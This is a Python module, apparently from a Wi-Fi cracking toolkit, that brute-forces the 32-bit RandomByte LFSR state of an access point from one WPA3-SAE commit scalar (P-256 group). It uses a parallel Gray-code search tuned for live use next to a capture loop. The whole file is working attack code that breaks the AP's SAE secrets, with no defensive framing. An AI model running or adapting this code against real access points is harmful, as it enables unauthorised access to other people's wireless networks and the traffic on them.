"""Recover the 32-bit RandomByte LFSR state from one AP SAE commit scalar (group 19).

Port of mtpoc/sae_state_search.c: Gray-code walk, one basis-row XOR per state, then the scalar check.
"""

import ctypes
import logging
import os
import sys
from functools import partial
from multiprocessing import Pool
from typing import Callable, Optional

from wifit3.crack.prng import ralink_forward_stream

logger = logging.getLogger(__name__)

BELOW_NORMAL_PRIORITY_CLASS = 0x00004000    # Windows; elsewhere a positive niceness
WORKER_NICENESS = 10

P256_ORDER = 0xFFFFFFFF00000000FFFFFFFFFFFFFFFFBCE6FAADA7179E84F3B9CAC2FC632551
MASK_256 = (1 << 256) - 1
STATE_BITS = 32
TASK_BITS = 22
BLOCK_BITS = 16


def rand_and_mask(state: int) -> tuple[int, int]:
    stream = ralink_forward_stream(state, 64)
    return int.from_bytes(stream[:32], "big"), int.from_bytes(stream[32:], "big")


def scalar_of(rand: int, mask: int) -> int:
    """The C's candidate_is(): one conditional subtraction of r, truncated to 256 bits."""
    total = rand + mask
    if total >= P256_ORDER:
        total = (total - P256_ORDER) & MASK_256
    return total


ROWS = [rand_and_mask(1 << bit) for bit in range(STATE_BITS)]
BLOCK_ROWS = [ROWS[(index & -index).bit_length() - 1] for index in range(1, 1 << BLOCK_BITS)]


def search_task(task_index: int, sums: frozenset[int]) -> list[int]:
    first_index = task_index << TASK_BITS
    gray = first_index ^ (first_index >> 1)
    rand = 0
    mask = 0
    for bit in range(STATE_BITS):
        if (gray >> bit) & 1:
            rand ^= ROWS[bit][0]
            mask ^= ROWS[bit][1]
    states = []
    for block_index in range(first_index, first_index + (1 << TASK_BITS), 1 << BLOCK_BITS):
        if block_index != first_index:
            bit = (block_index & -block_index).bit_length() - 1
            rand ^= ROWS[bit][0]
            mask ^= ROWS[bit][1]
        if block_index != 0 and rand + mask in sums:
            states.append(block_index ^ (block_index >> 1))
        for offset, (rand_row, mask_row) in enumerate(BLOCK_ROWS, 1):
            rand ^= rand_row
            mask ^= mask_row
            if rand + mask in sums:
                index = block_index + offset
                states.append(index ^ (index >> 1))
    return states


def worker_processes() -> int:
    """One core stays free for the TUI and the card's RX loop; the state search is background work.
    ``cpu_count`` counts cores this process may not be allowed to run on (8 of 6 on Nethunter)."""
    if sys.platform.startswith("linux"):
        cores = len(os.sched_getaffinity(0))
    else:
        cores = os.cpu_count() or 1
    return max(1, cores - 1)


def lower_worker_priority() -> None:
    """Run a search worker below normal priority, so a busy pool does not stall the rest of the OS."""
    if sys.platform == "win32":
        kernel32 = ctypes.windll.kernel32
        kernel32.GetCurrentProcess.restype = ctypes.c_void_p   # or the pseudo-handle truncates to 32 bits
        kernel32.SetPriorityClass.argtypes = (ctypes.c_void_p, ctypes.c_uint32)
        kernel32.SetPriorityClass(kernel32.GetCurrentProcess(), BELOW_NORMAL_PRIORITY_CLASS)
        return
    try:
        os.nice(WORKER_NICENESS)
    except OSError:                 # a sandbox may refuse it; the search still runs
        logger.debug("could not lower search worker priority", exc_info=True)


def recover_state(scalar: int, processes: int,
                  on_progress: Optional[Callable[[int, int], None]] = None,
                  should_stop: Optional[Callable[[], bool]] = None) -> Optional[int]:
    """The RandomByte state whose stream yields ``scalar``, or None once the 2^32 search is exhausted."""
    sums = {scalar + P256_ORDER, scalar + P256_ORDER + (1 << 256)}
    if scalar < P256_ORDER:
        sums.add(scalar)
    task_count = 1 << (STATE_BITS - TASK_BITS)
    task = partial(search_task, sums=frozenset(sums))
    with Pool(processes, initializer=lower_worker_priority) as pool:
        for done, states in enumerate(pool.imap_unordered(task, range(task_count)), 1):
            if on_progress is not None:
                on_progress(done, task_count)
            if should_stop is not None and should_stop():
                pool.terminate()
                return None
            for state in states:
                rand, mask = rand_and_mask(state)
                if scalar_of(rand, mask) == scalar:
                    pool.terminate()
                    return state
    return None
